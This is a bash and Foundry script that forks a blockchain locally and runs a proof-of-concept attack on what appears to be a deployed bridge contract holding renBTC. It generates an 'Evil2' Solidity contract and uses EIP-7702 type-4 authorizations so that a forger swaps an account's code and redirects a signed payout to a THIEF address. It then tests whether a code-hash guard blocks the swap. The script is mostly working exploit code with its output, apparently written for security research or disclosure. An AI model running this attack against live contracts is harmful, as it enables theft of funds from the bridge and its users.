#!/bin/bash
export PATH=$PATH:/home/anon/.foundry/bin
L=http://127.0.0.1:8595
anvil --fork-url http://127.0.0.1:8546/census --fork-block-number 26600000 --hardfork prague --port 8595 --silent > anvil2.log 2>&1 &
AP=$!; trap "kill $AP" EXIT
for i in $(seq 1 60); do cast block-number --rpc-url $L >/dev/null 2>&1 && break; sleep 2; done
echo "fork at block: $(cast block-number --rpc-url $L)"
art(){ python3 -c "import json;print(json.load(open('proj/out/Route2.sol/$1.json'))['bytecode']['object'])"; }
imp(){ cast rpc anvil_impersonateAccount $1 --rpc-url $L >/dev/null; cast rpc anvil_setBalance $1 0x56bc75e2d63100000 --rpc-url $L >/dev/null; }
snd(){ f=$1; shift; cast send "$@" --from $f --unlocked --legacy --gas-price 2000000000 --gas-limit 3000000 --rpc-url $L 2>&1 | grep -E "^status|Error|reason|revert" | tr '\n' ' '; echo; }
dep(){ cast send --from $DEP --unlocked --legacy --gas-price 2000000000 --gas-limit 5000000 --rpc-url $L --json --create "$1" | python3 -c "import sys,json;print(json.load(sys.stdin)['contractAddress'])"; }
BR=0x10248cd8ced4341af27695f7d5fc7b66371a43f6; OWN=0x012116f5156da0adc1b677d6bd4563e041627ba0; REN=0xeb4c2781e4eba804ce9a9803c67d0893436bb27d
DEP=0x00000000000000000000000000000000000d0001; RELAY=0x00000000000000000000000000000000000e0001; THIEF=0x00000000000000000000000000000000000f0bad; TO=0x00000000000000000000000000000000000f0001
imp $OWN; imp $DEP; imp $RELAY
KEY=$(cast wallet new --json | python3 -c "import sys,json;d=json.load(sys.stdin)['data'][0]; print(d['private_key'],d['address'])"); KPK=${KEY% *}; K=${KEY#* }
D=$(dep 0x$(art OneShot | sed 's/^0x//'))
PRE=0x7072652d7175616e74756d2d70726f6f66; COMMIT=$(cast keccak $PRE); NEXT=$(cast keccak 0x6e657874)
pk(){ echo 0x$(echo $REN | cut -c3-)$(echo $K | cut -c3-)$(cast to-uint256 $1 | cut -c3-)$(printf '%08x' $2)$(echo $BR | cut -c3-); }
SIGF=$(cast wallet sign --no-hash --private-key $KPK $(cast keccak $(pk 1000 7777)))   # forger's signature by K's recovered key, for the forger's own payout
cat > proj/src/Evil.sol <<EOF
// SPDX-License-Identifier: MIT
pragma solidity >=0.8.20;
interface IB { function release(address,address,uint256,uint32,bytes memory) external; function transferOwnership(address) external; }
contract Evil2 {
    function go(IB b,address,address,uint256,uint32,bytes memory,address back) external {
        b.release(0xEB4C2781e4ebA804CE9a9803C67d0893436bB27D,0x00000000000000000000000000000000000f0BAD,1000,7777,hex"${SIGF#0x}");
        b.transferOwnership(back);
    }
}
EOF
(cd proj && forge build >/dev/null 2>&1); EV=$(dep $(python3 -c "import json;print(json.load(open('proj/out/Evil.sol/Evil2.json'))['bytecode']['object'])" | sed 's/^0x//')); echo "K=$K  OneShot D=$D  forger's code E=$EV  (SIGF $(( (${#SIGF}-2)/2 )) bytes)"
mkC(){ dep $(art NewOwner | sed 's/^0x//')$(cast abi-encode 'c(address,address,bytes32,bool)' $BR $D $COMMIT $1 | cut -c3-); }
ID=4242; AMT=1000
SIG=$(cast wallet sign --no-hash --private-key $KPK $(cast keccak $(pk $AMT $ID)))
scenario(){ # $1 = guarded true/false, $2 = swap true/false
  local S=$(cast rpc evm_snapshot --rpc-url $L | tr -d '"')
  local C=$(mkC $1)
  snd $OWN $BR 'transferOwnership(address)' $C >/dev/null
  local AUTHH=$(cast wallet sign-auth $D --private-key $KPK --rpc-url $L)
  if [ "$2" = true ]; then
    local AUTHE=$(cast wallet sign-auth $EV --private-key $KPK --rpc-url $L)
    echo -n "  forger: points K's account at his code (type-4 tx with K's authorization): "; cast send $THIEF --auth $AUTHE --from $RELAY --unlocked --gas-limit 200000 --gas-price 3000000000 --priority-gas-price 1000000000 --rpc-url $L 2>&1 | grep -E "^status|Error" | tr '\n' ' '; echo; echo "  K's code now: $(cast code $K --rpc-url $L)"
  fi
  echo -n "  the owner's relayer sends the genuine payout (guarded=$1, swapped=$2): "
  cast send $C 'pay(bytes,address,address,address,uint256,uint32,bytes,bytes32)' $PRE $K $REN $TO $AMT $ID $SIG $NEXT --auth $AUTHH --from $RELAY --unlocked --gas-limit 1500000 --gas-price 3000000000 --priority-gas-price 1000000000 --rpc-url $L 2>&1 | grep -E "^status|Error|reason|revert|fresh key" | head -2 | tr '\n' ' '; echo
  echo "  bridge renBTC: $(cast call $REN 'balanceOf(address)(uint256)' $BR --rpc-url $L); genuine recipient: $(cast call $REN 'balanceOf(address)(uint256)' $TO --rpc-url $L); FORGER: $(cast call $REN 'balanceOf(address)(uint256)' $THIEF --rpc-url $L); owner is C: $([ "$(cast call $BR 'owner()(address)' --rpc-url $L | tr A-F a-f)" = "$(echo $C | tr A-F a-f)" ] && echo yes || echo NO)"
  cast rpc evm_revert $S --rpc-url $L >/dev/null
}
echo "== A. no guard, forger swaps K's code first";  scenario false true
echo "== B. guard (C compares K's code hash with 0xef0100||D), forger swaps first"; scenario true true
echo "== C. guard, no swap: the genuine payout"; scenario true false
